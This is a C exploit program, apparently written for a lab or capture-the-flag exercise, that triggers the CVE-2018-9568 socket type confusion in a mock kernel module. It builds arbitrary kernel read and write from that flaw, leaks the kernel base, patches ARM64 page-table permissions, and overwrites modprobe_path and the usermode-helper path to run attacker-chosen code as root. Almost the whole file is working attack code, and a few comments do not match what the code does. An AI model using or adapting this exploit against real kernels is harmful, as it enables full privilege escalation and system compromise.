/*
 * CVE-2018-9568 Free List Corruption Trigger
 * 
 * This program triggers free-list corruption by exploiting
 * the vulnerability in the mock kernel module.
 * 
 * Exploitation flow:
 * 1. Create an IPv6 socket (TCPv6 slab, 1280 bytes)
 * 2. Convert it to IPv4 (sk_prot changes, sk_prot_creator stays TCPv6)
 * 3. Simulate accept() (allocate a child socket with TCPv4 size, 1024 bytes)
 * 4. Free the child socket so a TCPv4-sized object returns to the TCPv6 slab
 * 5. Store the free pointer at the wrong offset to induce free-list corruption
 */

#include <stdio.h>
#include <stdlib.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/ioctl.h>
#include <string.h>
#include <arpa/inet.h> 
#include <stdint.h>
#include "ex_type_confusion.h"
#include "roguard_kernel_layout.h"

#define DEVICE_PATH "/dev/cve_mockup"

int id; 
void print_banner(const char *msg)
{
    printf("\n");
    printf("========================================================\n");
    printf("%s\n", msg);
    printf("========================================================\n");
}

static void print_bounded_str(const char *label, const char *s, size_t maxlen)
{
    size_t n = strnlen(s, maxlen);
    printf("  %s: %.*s\n", label, (int)n, s);
}

void print_socket_info(int fd, int sock_id)
{
    struct socket_info info;
    int ret;

    memset(&info, 0, sizeof(info));
    info.sock_id = sock_id;

    ret = ioctl(fd, CVE_GET_SOCKET_INFO, &info);
    if (ret < 0) {
        perror("Failed to get socket info");
        return;
    }

    printf("\n[Socket Info - ID %d]\n", info.sock_id);
    printf("  Type: %s\n", info.is_ipv6 ? "IPv6" : "IPv4");

    printf("  sk_prot: %.*s (size=%zu)\n",
           (int)sizeof(info.sk_prot_name), info.sk_prot_name,
           info.sk_prot_obj_size);

    printf("  sk_prot_creator: %.*s (size=%zu)\n",
           (int)sizeof(info.sk_prot_creator_name), info.sk_prot_creator_name,
           info.sk_prot_creator_obj_size);

    printf("  Object address: 0x%lx\n", info.obj_addr);

    if (info.sk_prot_obj_size != info.sk_prot_creator_obj_size) {
        printf("  ⚠️  WARNING: Size mismatch!\n");
        printf("      Allocated(cache): %zu bytes\n", info.sk_prot_obj_size);
        printf("      Free(cache):      %zu bytes\n", info.sk_prot_creator_obj_size);
    }

    if (info.obj_magic != 0) {
        printf("\n  [sock_obj_common]\n");
        printf("  magic=0x%08x ver=%u proto_id=%u obj_size=%u flags=0x%x\n",
               info.obj_magic, info.obj_version, info.obj_proto_id,
               info.obj_size, info.obj_flags);

        printf("  alloc: jiffies=%llu pid=%u comm=%.*s cpu=%u state=%u\n",
               (unsigned long long)info.obj_alloc_jiffies,
               info.obj_alloc_pid,
               (int)sizeof(info.obj_alloc_comm), info.obj_alloc_comm,
               info.obj_alloc_cpu,
               info.obj_state);

        print_bounded_str("tag_v4", info.tag_v4, sizeof(info.tag_v4));
        print_bounded_str("tag_v6", info.tag_v6, sizeof(info.tag_v6));

        if (info.tcp_id != 0) {
            char saddr_str[INET_ADDRSTRLEN] = {0};
            char daddr_str[INET_ADDRSTRLEN] = {0};

            struct in_addr sa = { .s_addr = info.saddr };
            struct in_addr da = { .s_addr = info.daddr };

            inet_ntop(AF_INET, &sa, saddr_str, sizeof(saddr_str));
            inet_ntop(AF_INET, &da, daddr_str, sizeof(daddr_str));

            printf("\n  [tcp_sock_obj]\n");
            printf("  id=%llu %s:%u -> %s:%u\n",
                   (unsigned long long)info.tcp_id,
                   saddr_str, (unsigned)ntohs(info.sport),
                   daddr_str, (unsigned)ntohs(info.dport));

            printf("  seq_hint=0x%08x ack_hint=0x%08x\n",
                   info.seq_hint, info.ack_hint);
        }
    } else {
        printf("\n  [sock_obj_common] (not available)\n");
    }
}

// https://lkmidas.github.io/posts/20210223-linux-kernel-pwn-modprobe/
void get_flag(void){
    puts("[*] Returned to userland, setting up for fake modprobe");
    
    system(ROGUARD_SHARED_UMH_SETUP_CMD);
    system("chmod +x " ROGUARD_SHARED_UMH_PATH);

    system("echo -ne '\\xff\\xff\\xff\\xff' > /tmp/dummy");
    system("chmod +x /tmp/dummy");

    puts("[*] Run unknown file");
    system("/tmp/dummy");
    system("ls -al /tmp/");

    exit(0);
}

static int do_ioctl(int fd, unsigned long req, void *arg)
{
    if (ioctl(fd, req, arg) < 0) { perror("ioctl"); return -1; }
    return 0;
}

static __u64 kread64(int fd, __u64 kaddr)
{
    int ret = 0;
    // Leak  
    printf("\nStep 2-3: Clone socket (accept simulation)\n");
    struct cve_clone_req {
        int sock_id;
        char tag[64];
    };

    struct cve_clone_req req = {0};
    req.sock_id = 1;
    
    __u8 payload[64] = {0};
    __u64 regoffset_table = kaddr;

    memset(payload, 'A', 36);
    memcpy(payload + 36, &regoffset_table, 8);

    memcpy(req.tag, payload, sizeof(req.tag));
    
    ret = ioctl(fd, CVE_CLONE_SOCKET, &req);
    if (ret < 0) {
        perror("Failed to clone socket");
        close(fd);
        return 1;
    }
    
    struct socket_info info;
    info.sock_id = ret;
    ret = ioctl(fd, CVE_GET_SOCKET_INFO, &info);
        if (ret < 0) {
        perror("Failed to clone socket");
        close(fd);
        return 1;
    }

    __u64 value = info.tcp_id;
    return value;
}

static void kwrite64(int fd, __u64 val, int s_id)
{
    int ret;
    struct cve_set_tcp_id_req req = {
        .sock_id = s_id,
        .new_id  = val,
    };

    ret = ioctl(fd, CVE_SET_TCP_ID, &req);
    if (ret < 0) {
        perror("Failed to clone socket");
        close(fd);
    }
}

__u64 phys_offset;
static int make_static_usermodehelper_rw(int fd, __u64 kpgd_base, __u64 static_va)
{
    __u64 target_va = static_va;
    __u64 pgd_index = PGD_INDEX(target_va);
    __u64 pmd_index = PMD_INDEX(target_va);

    __u64 pgd_entry_va = kpgd_base + pgd_index * sizeof(__u64);
    __u64 desc;

    printf("\t[*] PGD base  : 0x%016llx\n", (unsigned long long)kpgd_base);
    printf("\t[*] target VA : 0x%016llx\n", (unsigned long long)target_va);
    printf("\t[*] PGD entry @ 0x%016llx\n", (unsigned long long)pgd_entry_va);

    desc = kread64(fd, pgd_entry_va);
    printf("\t[*] PGD entry val = 0x%016llx\n", (unsigned long long)desc);

    __u64 pmd_table_va = roguard_pte_to_va(desc, phys_offset);
    printf("\t[*] PMD table VA = 0x%016llx\n", (unsigned long long)pmd_table_va);

    __u64 pmd_entry_va = pmd_table_va + pmd_index * sizeof(__u64);
    printf("\t[*] PMD entry @ 0x%016llx\n", (unsigned long long)pmd_entry_va);

    desc = kread64(fd, pmd_entry_va);
    printf("\t[*] PMD entry old = 0x%016llx\n", (unsigned long long)desc);

    __u64 old = desc;
    __u64 newv = old & ~(AP1_BIT | AP2_BIT);   // AP[2:1] = 00 → EL0/EL1 RW
    if (newv == old) {
        puts("\t[*] PMD AP already 00 (no change)");
        return 0;
    }

    kwrite64(fd, newv, 5);
    printf("\t[*] PMD entry patched: old=0x%016llx -> new=0x%016llx\n",
           (unsigned long long)old, (unsigned long long)newv);

    desc = kread64(fd, pmd_entry_va);
    printf("\t[*] PMD entry now = 0x%016llx\n", (unsigned long long)desc);


    return 0;
}

uint64_t pack8(const char s[8])
{
    uint64_t v;
    memcpy(&v, s, 8);
    return v;
}

int main(int argc, char *argv[])
{
    int fd;
    int parent_sock, child_sock;
    int ret;

    printf("CVE-2018-9568 Exploit\n");
    printf("===========================================\n\n");

    fd = open(DEVICE_PATH, O_RDWR);
    if (fd < 0) {
        perror("Failed to open device");
        printf("\nPlease load the kernel module first:\n");
        printf("  sudo insmod cve_2018_9568_mockup.ko\n");
        return 1;
    }
    printf("✓ Device opened: %s\n", DEVICE_PATH);

    /* ===== Scenario 2: Exploitation ===== */
    print_banner("Scenario 2: FREE LIST CORRUPTION");

    printf("\n[Phase 1] Setup Type Confusion\n");
    printf("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n");

    printf("\nStep 2-1: Create IPv6 TCP socket\n");
    char tags[] = "AAAA ====  IPv6 ==== BBBB";
    ret = ioctl(fd, CVE_CREATE_IPV6_SOCKET, tags);
    if (ret < 0) {
        perror("Failed to create IPv6 socket");
        close(fd);
        return 1;
    }
    parent_sock = ret;
    printf("✓ IPv6 socket created: ID=%d\n", parent_sock);
    printf("  - Allocated from: TCPv6 slab (1280 bytes)\n");
    printf("  - sk_prot = TCPv6\n");
    printf("  - sk_prot_creator = TCPv6\n");
    print_socket_info(fd, parent_sock);


    printf("\nStep 2-2: Convert IPv6 -> IPv4 (IPV6_V6ONLY=0)\n");
    ioctl(fd, CVE_CONVERT_TO_IPV4, &parent_sock);
    if (ret < 0) {
        perror("Failed to convert to IPv4");
        close(fd);
        return 1;
    }
    print_socket_info(fd, parent_sock);
    id = parent_sock;

    // exploit
    __u64 value;
    __u64 linear_base = ROGUARD_SHARED_LINEAR_BASE;    
    __u64 regoffset_table = linear_base + ROGUARD_SHARED_REGOFFSET_TABLE_OFFSET;
    value = kread64(fd, regoffset_table);
    printf("[*] original value @ 0x%016llx\n", value);

    __u64 kbase = value - ROGUARD_SHARED_KBASE_LEAK_DELTA;
    __u64 modprobe_path_static = kbase + ROGUARD_SHARED_MODPROBE_PATH_STATIC_OFFSET;
    __u64 modprobe_path = kbase + ROGUARD_SHARED_MODPROBE_PATH_OFFSET;

    __u64 kpgd_base = kbase + ROGUARD_SHARED_KPGD_BASE_OFFSET;
    __u64 memstart_addr = kbase + ROGUARD_SHARED_MEMSTART_ADDR_OFFSET;
    
    printf("[*] kbase @ 0x%016llx\n", kbase);
    printf("[*] modprobe_path_static @ 0x%016llx\n", modprobe_path_static);
    printf("[*] modprobe_path @ 0x%016llx\n", modprobe_path);

    phys_offset = kread64(fd, memstart_addr);
    printf("[*] phys_offset @ 0x%016llx\n", phys_offset);
    
    puts("[*] change PTE permission of STATIC_USERMODEHELPER_PATH");
    if (make_static_usermodehelper_rw(fd, kpgd_base, modprobe_path_static)) {
        fprintf(stderr, "[-] failed to make STATIC_USERMODEHELPER_PATH RW\n");
        return 1;
    }
    
    puts("[*] wait until TLB cache (maybe?)");
    sleep(5);   

    puts("[*] overwrite STATIC_USERMODEHELPER_PATH with \"" ROGUARD_SHARED_UMH_PATH "\"");
    value = kread64(fd, modprobe_path_static);
    kwrite64(fd, (__u64)pack8(ROGUARD_SHARED_UMH_PATH_PADDED), 7);
    value = kread64(fd, modprobe_path_static);
    printf("\t[*] modprobe_path_static = 0x%016llx\n", (unsigned long long)value);

    puts("[*] overwrite modprobe_path with \"/system/bin/modprobe\"");
    value = kread64(fd, modprobe_path);
    kwrite64(fd, (__u64)pack8("/hello\x00\x00"), 9);
    value = kread64(fd, modprobe_path);
    printf("\t[*] modprobe_path = 0x%016llx\n", (unsigned long long)value);

    get_flag();

    close(fd);

    return 0;
}
